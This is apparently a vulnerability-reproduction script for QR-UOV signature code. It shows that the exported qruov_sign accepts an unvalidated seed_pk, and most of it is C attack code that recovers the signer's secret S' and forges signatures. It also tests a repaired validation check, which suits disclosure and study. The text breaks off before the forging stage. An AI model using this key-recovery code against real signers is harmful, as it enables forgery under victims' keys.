#!/usr/bin/env python3
"""Reproduce QR-UOV-10: exported qruov_sign accepts an unvalidated caller-supplied
seed_pk, enabling full S' recovery under fresh randomness.

Across all three submitted C trees (Reference_Implementation/ref,
Optimized_Implementation/opt, Optimized_Implementation/avx2) and all 15
parameter sets, the exported core signing function

    int qruov_sign(const SEED_PK seed_pk, const SEED_SK seed_sk,
                   const SEED_SK seed_y, const SEED_SK seed_r,
                   const SEED_SK seed_sol, const uint8_t msg[],
                   size_t msg_len, SALT sig_r, SIG_S sig_s);

in qruov.h:81 accepts seed_pk and seed_sk as separate parameters and expands
(P_1', P_2') from the caller-supplied seed_pk without checking whether
seed_pk == prepare_seed_pk_from_seed(seed_sk).  By contrast, QR-UOV-spec.pdf
Algorithm 2 (p. 18) derives seed_pk internally from seed_sk, and the NIST
wrapper crypto_sign (sign.c:30) always calls prepare_seed_pk_from_seed before
invoking qruov_sign; therefore NIST crypto_sign and the specification are
unaffected.

If a caller passes attacker-chosen seed_pk' values to qruov_sign while keeping
seed_sk fixed — even with completely fresh independent randomness
(seed_y, seed_r, seed_sol) on every call — every signature (sig_r, (v, o))
satisfies the quadratic verification identity for the alternate public key
P_3'^(eq) = -S'^T P_1'^(eq) S' + S'^T P_2'^(eq) + P_2'^(eq)^T S':

  1. Collecting Q >= L*M*(M+1)/2 signatures under one wrong seed_pk' linearly
     recovers all m matrices P_3'^(eq) over F_q via one shared Q x D system.
  2. Stacking K total seed_pk values (1 real pk + (K - 1) wrong seed_pk's
     with K*m >= V(V+3)/2) gives K*m diagonal equations per column a of S'
     over A = F_q[x]/(f).
  3. Computing one left-kernel basis N of the shared public K*m x V(V+1)/2
     matrix M_quad (built from P_1' alone) annihilates all quadratic terms
     s_{a,i} s_{a,j} simultaneously, reducing every column a of S' to a tiny
     decoupled (K*m - V(V+1)/2) x V linear system over A:
         (N * P_2'_a) * s_a = 2^-1 * (N * P_3'_{a,a}).
  4. Solving those M linear systems recovers 100% of S' without touching
     seed_sk, enabling fresh-message signing under the victim's real pk that
     passes unmodified crypto_sign_open (rc == 0).

Controls:
  - Cross-tree parity: unmodified ref, opt, and avx2 all accept mismatched
    seed_pk' in qruov_sign and produce byte-identical signatures.
  - Honest NIST crypto_sign & spec Alg. 2 control: sign.c:30 derives seed_pk
    from seed_sk across all three trees; spec Alg. 2 derives seed_pk internally.
  - Repaired qruov_sign validation control: adding a 4-line seed_pk equality
    check at the top of qruov_sign keeps honest calls byte-identical (rc == 0)
    while rejecting every mismatched seed_pk' (rc == -1, 0 signatures released).

Builds strictly inside tempfile.TemporaryDirectory().
Exit status: 0 PASS, 1 FAIL, 77 SKIP (missing gcc, OpenSSL, or pdftotext).
"""

from __future__ import annotations

import argparse
import hashlib
import json
import math
import os
import platform
import re
import shutil
import subprocess
import tempfile
import time
import unicodedata
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path


HERE = Path(__file__).resolve().parent
SPEC = HERE / "QR-UOV-spec.pdf"
PACKAGE = "submission/QR_UOV - Round3"
BASE = HERE / PACKAGE
TREES = (
    "Reference_Implementation/ref",
    "Optimized_Implementation/opt",
    "Optimized_Implementation/avx2",
)
REF = BASE / TREES[0]
OPT = BASE / TREES[1]
AVX2 = BASE / TREES[2]

CANDIDATE = "QR-UOV-10"
EVIDENCE = (
    "Pins qruov.h, qruov_common.c, qruov_common.h, sign.c, qrop.c, qruov.c, "
    "qruov_param.h, qruov_tau.h, and prg.c across ref, opt, and avx2 plus "
    "QR-UOV-spec.pdf; verifies cross-tree mismatched-seed_pk acceptance across "
    "unmodified ref, opt, and avx2; executes a full end-to-end key recovery on "
    "1q127L3-shake using 26 wrong seed_pk' values x 540 fresh-randomness "
    "unmodified qruov_sign calls (14,040 calls total, 0 randomness reuse) to "
    "recover 100% of S' (2,808/2,808 bytes) and forge a fresh message accepted "
    "(rc == 0) by unmodified crypto_sign_open; verifies honest NIST crypto_sign "
    "and spec Algorithm 2 controls plus a repaired qruov_sign validation control."
)

SPEC_SHA256 = "23100e20c4b442c6e30ee449def82158c7b6ac5e4eb5c77869587075ddba9958"
COMMON_PINS = {
    "qruov.h": "a8d1a024bb57692f4862d6e4b4914230477c799d8d02370b339ab59c419cbb88",
    "qruov_common.c": "0a551833d268ea855851a4c3d4f6517d7d70219b88d3873a0f51caaccd5d8117",
    "qruov_common.h": "5ab8a582cf5d2400f669fad7475db0e8799fb554bfbbd42884ada95c6f4b02b1",
    "sign.c": "cd382656c4aecbee12e44146d8661b2b8337fd9ff799f1bd90107e64b8b8d10f",
    "qrop.c": "e9e254f217500de9a019e6326e8ee02c6d6b027f47d8664c319faa2fa217c30d",
    "qruov_param.h": "4986e3bc6c3aebfb51ed25dfb43fb2d393948192c83d30aaae40af8f0b92f7c3",
    "qruov_tau.h": "83d3cd12dd71f9f743f5f66635f6463dbc18aa8b1d64f257c42ace621881f32c",
    "prg.c": "46ba65541614414fb0763ced82bacb485e0e96adfd3025ac2d5d44a0e8e1ff1e",
}
TREE_QRUOV_C_PINS = {
    "Reference_Implementation/ref/qruov.c":
        "7d64ccbc16512a99c60d4f8358a862b3330f3cdb89e9cb81e9ade798f65659ec",
    "Optimized_Implementation/opt/qruov.c":
        "c7ddf267a4eec3f75d426b4d1a3d61160dc555fde87c9c08fad2de1100943ef4",
    "Optimized_Implementation/avx2/qruov.c":
        "42efd085c468581f691bea10788b9dae78c559c0c3321d48e1fbcf1260a96a9d",
}

# All 15 parameter sets: (name, category, q, L, v, m, is_main)
ALL_PARAMS = (
    ("1q127L3",  "I",   127,  3,  156,  54, True),
    ("1q127L10", "I",   127, 10,  540,  60, True),
    ("3q127L3",  "III", 127,  3,  228,  78, True),
    ("3q127L10", "III", 127, 10,  820,  90, True),
    ("5q127L3",  "V",   127,  3,  306, 105, True),
    ("5q127L10", "V",   127, 10, 1040, 110, True),
    ("1q31L3",   "I",    31,  3,  165,  60, False),
    ("3q31L3",   "III",  31,  3,  246,  87, False),
    ("5q31L3",   "V",    31,  3,  324, 114, False),
    ("1q31L10",  "I",    31, 10,  600,  70, False),
    ("3q31L10",  "III",  31, 10,  890, 100, False),
    ("5q31L10",  "V",    31, 10, 1120, 120, False),
    ("1q7L10",   "I",     7, 10,  740, 100, False),
    ("3q7L10",   "III",   7, 10, 1100, 140, False),
    ("5q7L10",   "V",     7, 10, 1490, 190, False),
)

SPEC_QUOTES = {
    "alg2_sign_header": (18, "Algorithm 2 Sign(M,sk)"),
    "alg2_seedsk_from_sk": (18, "1: seedsk ← sk"),
    "alg2_expand_sk_derives_seedpk": (18, "Expandsk(seedsk)"),
    "alg2_expand_pk_uses_derived_seedpk": (18, "Expandpk(seedpk, i)"),
}

REF_SRCS = (
    "sign.c", "qruov_common.c", "qrop.c", "rng.c", "prg.c", "prim.c",
    "linsys.c", "qruov.c",
)
OPT_SRCS = (
    "sign.c", "qruov_common.c", "qrop.c", "rng.c", "prg.c", "prim.c",
    "linsys.c", "qruov.c", "emi_transform.c", "emi_transform_gen.c",
)
AVX2_SRCS = (
    "sign.c", "qruov_common.c", "qrop.c", "rng.c", "prg.c", "prim.c",
    "linsys.c", "qruov.c", "emi_transform.c", "emi_matrix.c",
    "emi_transform_gen.c", "helpers.c", "kernel.c", "x86aesni.c",
)

PROBE_C = r"""
#include <openssl/evp.h>
int main(void) { return EVP_shake256() == NULL; }
"""

AVX2_PROBE_C = r"""
#include <immintrin.h>
#include <stdint.h>
int main(void) {
    __m256i a = _mm256_set1_epi8(7);
    __m256i b = _mm256_add_epi8(a, a);
    uint8_t out[32];
    _mm256_storeu_si256((__m256i *)out, b);
    __m128i k = _mm_set1_epi8(3);
    __m128i c = _mm_aesenc_si128(k, k);
    return (out[0] != 14) || (_mm_cvtsi128_si32(c) == 0 && out[1] == 0);
}
"""

# Minimal single-call parity & repair-control driver compiled against
# unmodified ref/opt/avx2 as well as repaired temporary copies.
PARITY_DRIVER_C = r"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include "api.h"
#include "qruov.h"
#include "qrop.h"
#include "rng.h"

static void hex_print(const uint8_t *buf, size_t n)
{
    for (size_t i = 0; i < n; i++) printf("%02x", buf[i]);
}

int main(int argc, char **argv)
{
    unsigned char ent[48];
    for (int i = 0; i < 48; i++) ent[i] = (unsigned char)(0xA5u ^ (unsigned char)(i * 7 + 3));
    randombytes_init(ent, NULL, 256);

    uint8_t pk[CRYPTO_PUBLICKEYBYTES];
    uint8_t sk[CRYPTO_SECRETKEYBYTES];
    if (crypto_sign_keypair(pk, sk) != 0) return 2;

    SEED_PK real_seed_pk;
    memcpy(real_seed_pk, pk, SEED_PK_LEN);

    const uint8_t msg[] = "QR-UOV-10 parity check message";
    const size_t msg_len = sizeof(msg) - 1;

    SEED_SK seed_y, seed_r, seed_sol;
    for (size_t i = 0; i < SEED_SK_LEN; i++) {
        seed_y[i]   = (uint8_t)(0x11u + i);
        seed_r[i]   = (uint8_t)(0x41u + i);
        seed_sol[i] = (uint8_t)(0x71u + i);
    }

    qruov_init();

    if (argc > 1 && strcmp(argv[1], "control_repair") == 0) {
        SALT r_hon;
        SIG_S s_hon;
        int rc_hon = qruov_sign(real_seed_pk, sk, seed_y, seed_r, seed_sol,
                                msg, msg_len, r_hon, s_hon);
        int rejected = 0;
        int accepted = 0;
        for (int w = 1; w <= 26; w++) {
            SEED_PK wrong_pk;
            for (int b = 0; b < SEED_PK_LEN; b++) {
                wrong_pk[b] = (uint8_t)((w * 37 + b * 13 + 5) & 0xFF);
            }
            if (memcmp(wrong_pk, real_seed_pk, SEED_PK_LEN) == 0) wrong_pk[0] ^= 0xFF;
            SALT r_bad;
            SIG_S s_bad;
            int rc_bad = qruov_sign(wrong_pk, sk, seed_y, seed_r, seed_sol,
                                    msg, msg_len, r_bad, s_bad);
            if (rc_bad != 0) rejected++;
            else accepted++;
        }
        printf("rc_hon=%d rejected=%d accepted=%d hon_r=", rc_hon, rejected, accepted);
        hex_print(r_hon, SALT_LEN);
        printf(" hon_s=");
        hex_print(s_hon, SIG_S_COEFF_LEN);
        putchar('\n');
        return 0;
    }

    /* Default mode: check honest crypto_sign + mismatched qruov_sign */
    uint8_t sm[CRYPTO_BYTES + 64];
    unsigned long long smlen = 0;
    uint8_t m_out[CRYPTO_BYTES + 64];
    unsigned long long mlen = 0;
    int rc_cs = crypto_sign(sm, &smlen, msg, msg_len, sk);
    int rc_open = crypto_sign_open(m_out, &mlen, sm, smlen, pk);
    int honest_api_ok = (rc_cs == 0 && rc_open == 0 && mlen == msg_len &&
                         memcmp(m_out, msg, msg_len) == 0);

    SALT r_hon;
    SIG_S s_hon;
    int rc_hon = qruov_sign(real_seed_pk, sk, seed_y, seed_r, seed_sol,
                            msg, msg_len, r_hon, s_hon);

    SEED_PK wrong_seed_pk;
    for (int b = 0; b < SEED_PK_LEN; b++) wrong_seed_pk[b] = (uint8_t)(0x5Au + b);
    if (memcmp(wrong_seed_pk, real_seed_pk, SEED_PK_LEN) == 0) wrong_seed_pk[0] ^= 0xFF;

    SALT r_mis;
    SIG_S s_mis;
    int rc_mis = qruov_sign(wrong_seed_pk, sk, seed_y, seed_r, seed_sol,
                            msg, msg_len, r_mis, s_mis);

    /* Alternate P3' for (wrong_seed_pk, sk) to verify the mismatched sig */
    uint8_t alt_p3[P3_SERIALIZED_LEN];
    qruov_keygen(wrong_seed_pk, sk, alt_p3);
    int v_alt = qruov_verify(wrong_seed_pk, alt_p3, msg, msg_len, r_mis, s_mis);
    int v_real = qruov_verify(real_seed_pk, pk + SEED_PK_LEN, msg, msg_len, r_mis, s_mis);

    printf("honest_api_ok=%d rc_hon=%d rc_mis=%d v_alt=%d v_real=%d hon_r=",
           honest_api_ok, rc_hon, rc_mis, v_alt, v_real);
    hex_print(r_hon, SALT_LEN);
    printf(" hon_s=");
    hex_print(s_hon, SIG_S_COEFF_LEN);
    printf(" mis_r=");
    hex_print(r_mis, SALT_LEN);
    printf(" mis_s=");
    hex_print(s_mis, SIG_S_COEFF_LEN);
    putchar('\n');
    return 0;
}
"""

# Full end-to-end attack driver for 1q127L3-shake linked against UNMODIFIED
# submitted QR-UOV C sources (avx2 when supported, else ref).
#
# Strict attacker/victim separation:
#   - Victim generates (real_pk, victim_sk) via unmodified crypto_sign_keypair.
#   - Oracle exposes ONLY qruov_sign(seed_pk', victim_sk, fresh_y, fresh_r,
#     fresh_sol, msg, msg_len, sig_r, sig_s) with unique fresh randomness on
#     every call (0 reuse).  Attacker code NEVER reads victim_sk or true sd.
#   - Stage 1 recovers all 26 alternate pk_p3's from 26 x 540 = 14,040 calls.
#   - Stage 2 computes the 80 x 1458 left kernel N of public M_quad over
#     A = F_127[x]/(x^3 - x - 1) using a pthread barrier worker pool.
#   - Stage 3 solves 18 decoupled 80 x 52 linear systems over A to recover
#     100% of S' (2,808 bytes).
#   - Stage 4 signs a fresh never-queried message using ONLY (real_pk[:16],
#     recovered_S') and verifies via unmodified crypto_sign_open(..., real_pk).
ATTACK_DRIVER_C = r"""
#define _POSIX_C_SOURCE 200809L
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#include "api.h"
#include "fql.h"
#include "gf.h"
#include "prg.h"
#include "prim.h"
#include "qrop.h"
#include "qruov.h"
#include "qruov_common.h"
#include "rng.h"

#if (QRUOV_q != 127) || (QRUOV_L != 3) || (QRUOV_V != 52) || (QRUOV_M != 18) || (QRUOV_m != 54)
#error "ATTACK_DRIVER_C is specialized for 1q127L3 (q=127, L=3, V=52, M=18, m=54)"
#endif

enum {
    K_WRONG = 26,
    K_TOTAL = 27,              /* 1 real pk + 26 wrong seed_pk's */
    Q_SIGS  = 540,             /* signatures per wrong seed_pk' (> 513 = P3_EQ_COEFF_LEN) */
    D_P3    = P3_EQ_COEFF_LEN, /* 513 */
    D_QUAD  = (QRUOV_V * (QRUOV_V + 1)) / 2, /* 1378 */
    R_EQS   = K_TOTAL * QRUOV_m,             /* 1458 */
    D_KER   = R_EQS - D_QUAD,                /* 80 */
    INV2_Q  = 64                             /* 2^-1 mod 127 */
};

static double now_sec(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec * 1e-9;
}

static inline uint8_t mod127_u32(uint32_t x)
{
    x = (x & 127u) + (x >> 7);
    x = (x & 127u) + (x >> 7);
    if (x >= 127u) x -= 127u;
    if (x >= 127u) x -= 127u;
    return (uint8_t)x;
}

static inline void fql3_mul(uint8_t out[3], const uint8_t a[3], const uint8_t b[3])
{
    /* F_127[x]/(x^3 - x - 1): x^3 = 1 + x, x^4 = x + x^2 */
    uint32_t a0 = a[0], a1 = a[1], a2 = a[2];
    uint32_t b0 = b[0], b1 = b[1], b2 = b[2];
    uint32_t c0 = a0 * b0 + a1 * b2 + a2 * b1;
    uint32_t c1 = a0 * b1 + a1 * b0 + a1 * b2 + a2 * b1 + a2 * b2;
    uint32_t c2 = a0 * b2 + a1 * b1 + a2 * b0 + a2 * b2;
    out[0] = mod127_u32(c0);
    out[1] = mod127_u32(c1);
    out[2] = mod127_u32(c2);
}

static void fql3_inv(uint8_t out[3], const uint8_t a[3])
{
    /* a^(127^3 - 2) in F_{127^3}; 127^3 - 2 = 2048381 = 0x1F417D */
    uint32_t e = 2048381u;
    uint8_t res[3] = {1, 0, 0};
    uint8_t base[3] = {a[0], a[1], a[2]};
    uint8_t tmp[3];
    while (e) {
        if (e & 1u) {
            fql3_mul(tmp, res, base);
            memcpy(res, tmp, 3);
        }
        e >>= 1;
        if (e) {
            fql3_mul(tmp, base, base);
            memcpy(base, tmp, 3);
        }
    }
    memcpy(out, res, 3);
}

static inline int fql3_is_zero(uint8_t a0, uint8_t a1, uint8_t a2)
{
    return (a0 | a1 | a2) == 0;
}

static void derive_bytes(uint8_t *out, size_t out_len,
                         const char *tag, uint32_t w, uint32_t k)
{
    shake256 st;
    uint8_t meta[8];
    meta[0] = (uint8_t)(w >> 24); meta[1] = (uint8_t)(w >> 16);
    meta[2] = (uint8_t)(w >> 8);  meta[3] = (uint8_t)(w);
    meta[4] = (uint8_t)(k >> 24); meta[5] = (uint8_t)(k >> 16);
    meta[6] = (uint8_t)(k >> 8);  meta[7] = (uint8_t)(k);
    shake256_init(&st);
    shake256_update(&st, (const uint8_t *)tag, strlen(tag));
    shake256_update(&st, meta, sizeof(meta));
    shake256_digestfinal(&st, out, out_len);
    shake256_free(&st);
}

/* Feature maps matching opt/qruov.c exactly */
static void sym_features(uint8_t *dst, const uint8_t *vec, int len)
{
    size_t idx = 0;
    for (int i = 0; i < len; i++) {
        for (int j = i; j < len; j++) {
            uint8_t prod[QRUOV_L];
            fql3_mul(prod, &vec[i * QRUOV_L], &vec[j * QRUOV_L]);
            if (i != j) {
                fql_add(prod, prod, prod);
            }
            fql_perm(&dst[idx], prod);
            idx += QRUOV_L;
        }
    }
}

static void rect_features(uint8_t *dst, const uint8_t *a, int rows,
                          const uint8_t *b, int cols)
{
    size_t idx = 0;
    for (int i = 0; i < rows; i++) {
        for (int j = 0; j < cols; j++) {
            uint8_t prod[QRUOV_L];
            fql3_mul(prod, &a[i * QRUOV_L], &b[j * QRUOV_L]);
            fql_perm(&dst[idx], prod);
            idx += QRUOV_L;
        }
    }
}

static uint8_t dot_mod127(const uint8_t *a, const uint8_t *b, size_t n)
{
    uint32_t s = 0;
    for (size_t i = 0; i < n; i++) s += (uint32_t)a[i] * b[i];
    return (uint8_t)(s % 127u);
}

/* Solve A * X = B over F_127: A is Q_SIGS x D_P3, B is Q_SIGS x QRUOV_m.
 * Outputs X (D_P3 x QRUOV_m, row-major [coeff][eq]), rank, and overdetermined
 * check mismatches. */
static int solve_p3_fq(uint8_t *A, uint8_t *B, uint8_t *X_out,
                       int *rank_out, int *resid_err_out)
{
    const int R = Q_SIGS;
    const int C = D_P3;
    const int M = QRUOV_m;
    int row = 0;

    for (int col = 0; col < C && row < R; col++) {
        int piv = -1;
        for (int i = row; i < R; i++) {
            if (A[i * C + col] != 0) { piv = i; break; }
        }
        if (piv < 0) continue;
        if (piv != row) {
            for (int j = col; j < C; j++) {
                uint8_t t = A[row * C + j];
                A[row * C + j] = A[piv * C + j];
                A[piv * C + j] = t;
            }
            for (int j = 0; j < M; j++) {
                uint8_t t = B[row * M + j];
                B[row * M + j] = B[piv * M + j];
                B[piv * M + j] = t;
            }
        }
        uint8_t inv = gf_inv(A[row * C + col]);
        uint8_t *Arow = &A[row * C];
        uint8_t *Brow = &B[row * M];
        for (int j = col; j < C; j++) Arow[j] = mod127_u32((uint32_t)Arow[j] * inv);
        for (int j = 0; j < M; j++) Brow[j] = mod127_u32((uint32_t)Brow[j] * inv);

        for (int i = 0; i < R; i++) {
            if (i == row) continue;
            uint8_t f = A[i * C + col];
            if (f == 0) continue;
            uint8_t mf = (uint8_t)(127u - f);
            uint8_t *Ai = &A[i * C];
            uint8_t *Bi = &B[i * M];
            Ai[col] = 0;
            for (int j = col + 1; j < C; j++) {
                Ai[j] = mod127_u32((uint32_t)Ai[j] + (uint32_t)mf * Arow[j]);
            }
            for (int j = 0; j < M; j++) {
                Bi[j] = mod127_u32((uint32_t)Bi[j] + (uint32_t)mf * Brow[j]);
            }
        }
        row++;
    }

    *rank_out = row;
    int errs = 0;
    for (int i = row; i < R; i++) {
        for (int j = 0; j < M; j++) {
            if (B[i * M + j] != 0) errs++;
        }
    }
    *resid_err_out = errs;
    if (row != C || errs != 0) return -1;

    /* Copy solution X_out[eq * D_P3 + coeff] = B[coeff * M + eq] */
    for (int eq = 0; eq < M; eq++) {
        for (int c = 0; c < C; c++) {
            X_out[eq * C + c] = B[c * M + eq];
        }
    }
    return 0;
}

/* Victim oracle context: ONLY exposes qruov_sign() with fixed victim_sk. */
typedef struct {
    SEED_SK victim_sk;
} victim_oracle_t;

static int oracle_sign_wrong_pk(const victim_oracle_t *oracle,
                                const SEED_PK seed_pk_chosen,
                                const SEED_SK seed_y,
                                const SEED_SK seed_r,
                                const SEED_SK seed_sol,
                                const uint8_t *msg, size_t msg_len,
                                SALT sig_r, SIG_S sig_s)
{
    return qruov_sign(seed_pk_chosen, oracle->victim_sk,
                      seed_y, seed_r, seed_sol,
                      msg, msg_len, sig_r, sig_s);
}

/* Shared Stage 1 work state across threads */
typedef struct {
    const victim_oracle_t *oracle;
    SEED_PK wrong_pks[K_WRONG];
    /* Recovered P3 for each wrong seed_pk: [w][eq][D_P3] */
    uint8_t *p3_rec;
    /* Collected salts and seeds for uniqueness checks */
    uint8_t *all_salts;     /* K_WRONG * Q_SIGS * SALT_LEN */
    uint8_t *all_seed_y;    /* K_WRONG * Q_SIGS * SEED_SK_LEN */
    uint8_t *all_seed_r;    /* K_WRONG * Q_SIGS * SEED_SK_LEN */
    uint8_t *all_seed_sol;  /* K_WRONG * Q_SIGS * SEED_SK_LEN */
    int ranks[K_WRONG];
    int resid_errs[K_WRONG];
    int sign_failures[K_WRONG];
    int status[K_WRONG];
    int next_w;
    pthread_mutex_t mu;
} stage1_ctx_t;

static void *stage1_worker(void *arg)
{
    stage1_ctx_t *ctx = (stage1_ctx_t *)arg;
    uint8_t *pi1_all = (uint8_t *)malloc((size_t)QRUOV_m * QRUOV_n1);
    uint8_t *pi2_all = (uint8_t *)malloc((size_t)QRUOV_m * QRUOV_n2);
    uint8_t *A = (uint8_t *)malloc((size_t)Q_SIGS * D_P3);
    uint8_t *B = (uint8_t *)malloc((size_t)Q_SIGS * QRUOV_m);
    if (!pi1_all || !pi2_all || !A || !B) abort();

    for (;;) {
        pthread_mutex_lock(&ctx->mu);
        int w = ctx->next_w++;
        pthread_mutex_unlock(&ctx->mu);
        if (w >= K_WRONG) break;

        const uint8_t *spk = ctx->wrong_pks[w];
        /* Expand public P1', P2' for this seed_pk' ONCE */
        prg pk_prg;
        prg_init(&pk_prg, spk);
        for (int eq = 0; eq < QRUOV_m; eq++) {
            uint8_t tmp1[QRUOV_tau_n1];
            uint8_t tmp2[QRUOV_tau_n2];
            prepare_pi1_coeffs_from_prg(tmp1, &pk_prg, (uint16_t)eq);
            memcpy(&pi1_all[(size_t)eq * QRUOV_n1], tmp1, QRUOV_n1);
            prepare_pi2_coeffs_from_prg(tmp2, &pk_prg, (uint16_t)eq);
            memcpy(&pi2_all[(size_t)eq * QRUOV_n2], tmp2, QRUOV_n2);
        }
        prg_free(&pk_prg);

        int sign_fails = 0;
        uint32_t ctr = 0;
        for (int k = 0; k < Q_SIGS; k++) {
            SEED_SK sy, sr, ssol;
            SALT sig_r;
            SIG_S sig_s;
            uint8_t msg[32];
            snprintf((char *)msg, sizeof(msg), "qruov10-w%02d-k%04d", w, k);
            size_t mlen = strlen((char *)msg);
            for (;;) {
                derive_bytes(sy,   SEED_SK_LEN, "QRUOV10-SY",   (uint32_t)w, ctr);
                derive_bytes(sr,   SEED_SK_LEN, "QRUOV10-SR",   (uint32_t)w, ctr);
                derive_bytes(ssol, SEED_SK_LEN, "QRUOV10-SSOL", (uint32_t)w, ctr);
                ctr++;
                if (oracle_sign_wrong_pk(ctx->oracle, spk, sy, sr, ssol,
                                         msg, mlen, sig_r, sig_s) == 0) {
                    break;
                }
                sign_fails++;
            }

            size_t flat = (size_t)w * Q_SIGS + (size_t)k;
            memcpy(&ctx->all_salts[flat * SALT_LEN], sig_r, SALT_LEN);
            memcpy(&ctx->all_seed_y[flat * SEED_SK_LEN], sy, SEED_SK_LEN);
            memcpy(&ctx->all_seed_r[flat * SEED_SK_LEN], sr, SEED_SK_LEN);
            memcpy(&ctx->all_seed_sol[flat * SEED_SK_LEN], ssol, SEED_SK_LEN);

            uint8_t t[QRUOV_m];
            compute_mu_and_hash(t, spk, msg, mlen, sig_r);

            const uint8_t *vin = sig_s;
            const uint8_t *oil = sig_s + QRUOV_V * QRUOV_L;
            uint8_t s11[QRUOV_n1];
            uint8_t s12[QRUOV_n2];
            sym_features(s11, vin, QRUOV_V);
            rect_features(s12, vin, QRUOV_V, oil, QRUOV_M);
            sym_features(&A[(size_t)k * D_P3], oil, QRUOV_M);

            for (int eq = 0; eq < QRUOV_m; eq++) {
                uint32_t v1 = dot_mod127(&pi1_all[(size_t)eq * QRUOV_n1], s11, QRUOV_n1);
                uint32_t v2 = dot_mod127(&pi2_all[(size_t)eq * QRUOV_n2], s12, QRUOV_n2);
                uint32_t known = (v1 + 2u * v2) % 127u;
                B[(size_t)k * QRUOV_m + (size_t)eq] = (uint8_t)((t[eq] + 127u - known) % 127u);
            }
        }

        ctx->sign_failures[w] = sign_fails;
        ctx->status[w] = solve_p3_fq(A, B,
                                     &ctx->p3_rec[(size_t)w * QRUOV_m * D_P3],
                                     &ctx->ranks[w], &ctx->resid_errs[w]);
    }

    free(B);
    free(A);
    free(pi2_all);
    free(pi1_all);
    return NULL;
}

/* Stage 2: Parallel forward elimination of C x R matrix M = M_quad^T over F_127^3 */
typedef struct {
    uint8_t *M0, *M1, *M2; /* C x R (1378 x 1458) SoA */
    int nthreads;
    pthread_barrier_t bar_start;
    pthread_barrier_t bar_done;
    /* Per-step broadcast parameters */
    int cur_row;
    int cur_col;
    int stop;
} elim_ctx_t;

typedef struct {
    elim_ctx_t *ctx;
    int tid;
} elim_arg_t;

static void *elim_worker(void *arg)
{
    elim_arg_t *ea = (elim_arg_t *)arg;
    elim_ctx_t *ctx = ea->ctx;
    const int tid = ea->tid;
    const int T = ctx->nthreads;
    const int C = D_QUAD;
    const int R = R_EQS;

    for (;;) {
        pthread_barrier_wait(&ctx->bar_start);
        if (ctx->stop) break;

        const int row = ctx->cur_row;
        const int col = ctx->cur_col;
        const uint8_t *p0 = &ctx->M0[(size_t)row * R];
        const uint8_t *p1 = &ctx->M1[(size_t)row * R];
        const uint8_t *p2 = &ctx->M2[(size_t)row * R];

        const int start_i = row + 1;
        const int total = C - start_i;
        const int chunk = (total + T - 1) / T;
        int i0 = start_i + tid * chunk;
        int i1 = i0 + chunk;
        if (i1 > C) i1 = C;

        for (int i = i0; i < i1; i++) {
            uint8_t *r0 = &ctx->M0[(size_t)i * R];
            uint8_t *r1 = &ctx->M1[(size_t)i * R];
            uint8_t *r2 = &ctx->M2[(size_t)i * R];
            uint8_t f0 = r0[col], f1 = r1[col], f2 = r2[col];
            if ((f0 | f1 | f2) == 0) continue;

            /* Pre-negate f in F_127^3 so elimination is r += (-f) * p */
            uint32_t nf0 = f0 ? (127u - f0) : 0u;
            uint32_t nf1 = f1 ? (127u - f1) : 0u;
            uint32_t nf2 = f2 ? (127u - f2) : 0u;
            uint32_t m00 = nf0;
            uint32_t m01 = nf2;
            uint32_t m02 = nf1;
            uint32_t m10 = nf1;
            uint32_t m11 = (nf0 + nf2) >= 127u ? (nf0 + nf2 - 127u) : (nf0 + nf2);
            uint32_t m12 = (nf1 + nf2) >= 127u ? (nf1 + nf2 - 127u) : (nf1 + nf2);
            uint32_t m20 = nf2;
            uint32_t m21 = nf1;
            uint32_t m22 = m11;

            r0[col] = 0; r1[col] = 0; r2[col] = 0;
            for (int j = col + 1; j < R; j++) {
                uint32_t b0 = p0[j], b1 = p1[j], b2 = p2[j];
                uint32_t t0 = r0[j] + m00 * b0 + m01 * b1 + m02 * b2;
                uint32_t t1 = r1[j] + m10 * b0 + m11 * b1 + m12 * b2;
                uint32_t t2 = r2[j] + m20 * b0 + m21 * b1 + m22 * b2;
                r0[j] = mod127_u32(t0);
                r1[j] = mod127_u32(t1);
                r2[j] = mod127_u32(t2);
            }
        }
        pthread_barrier_wait(&ctx->bar_done);
    }
    return NULL;
}

/* Solve 80 x 52 linear system A * s = b over F_{127^3}. */
static int solve_col_fql3(uint8_t A[D_KER][QRUOV_V][3],
                          uint8_t b[D_KER][3],
                          uint8_t s_out[QRUOV_V][3],
                          int *rank_out, int *resid_err_out)
{
    int row = 0;
    for (int col = 0; col < QRUOV_V && row < D_KER; col++) {
        int piv = -1;
        for (int i = row; i < D_KER; i++) {
            if (!fql3_is_zero(A[i][col][0], A[i][col][1], A[i][col][2])) {
                piv = i;
                break;
            }
        }
        if (piv < 0) continue;
        if (piv != row) {
            uint8_t tmp[3];
            for (int j = col; j < QRUOV_V; j++) {
                memcpy(tmp, A[row][j], 3);
                memcpy(A[row][j], A[piv][j], 3);
                memcpy(A[piv][j], tmp, 3);
            }
            memcpy(tmp, b[row], 3);
            memcpy(b[row], b[piv], 3);
            memcpy(b[piv], tmp, 3);
        }
        uint8_t inv[3], check[3], prod[3];
        fql3_inv(inv, A[row][col]);
        fql3_mul(check, A[row][col], inv);
        if (check[0] != 1 || check[1] != 0 || check[2] != 0) return -2;

        for (int j = col; j < QRUOV_V; j++) {
            fql3_mul(prod, A[row][j], inv);
            memcpy(A[row][j], prod, 3);
        }
        fql3_mul(prod, b[row], inv);
        memcpy(b[row], prod, 3);

        for (int i = 0; i < D_KER; i++) {
            if (i == row) continue;
            if (fql3_is_zero(A[i][col][0], A[i][col][1], A[i][col][2])) continue;
            uint8_t f[3];
            memcpy(f, A[i][col], 3);
            memset(A[i][col], 0, 3);
            for (int j = col + 1; j < QRUOV_V; j++) {
                fql3_mul(prod, f, A[row][j]);
                fql_sub(A[i][j], A[i][j], prod);
            }
            fql3_mul(prod, f, b[row]);
            fql_sub(b[i], b[i], prod);
        }
        row++;
    }

    *rank_out = row;
    int errs = 0;
    for (int i = row; i < D_KER; i++) {
        if (!fql3_is_zero(b[i][0], b[i][1], b[i][2])) errs++;
    }
    *resid_err_out = errs;
    if (row != QRUOV_V || errs != 0) return -1;
    for (int j = 0; j < QRUOV_V; j++) memcpy(s_out[j], b[j], 3);
    return 0;
}

/* Sign a fresh message using ONLY (real_seed_pk, recovered_sd) -- ZERO victim_sk! */
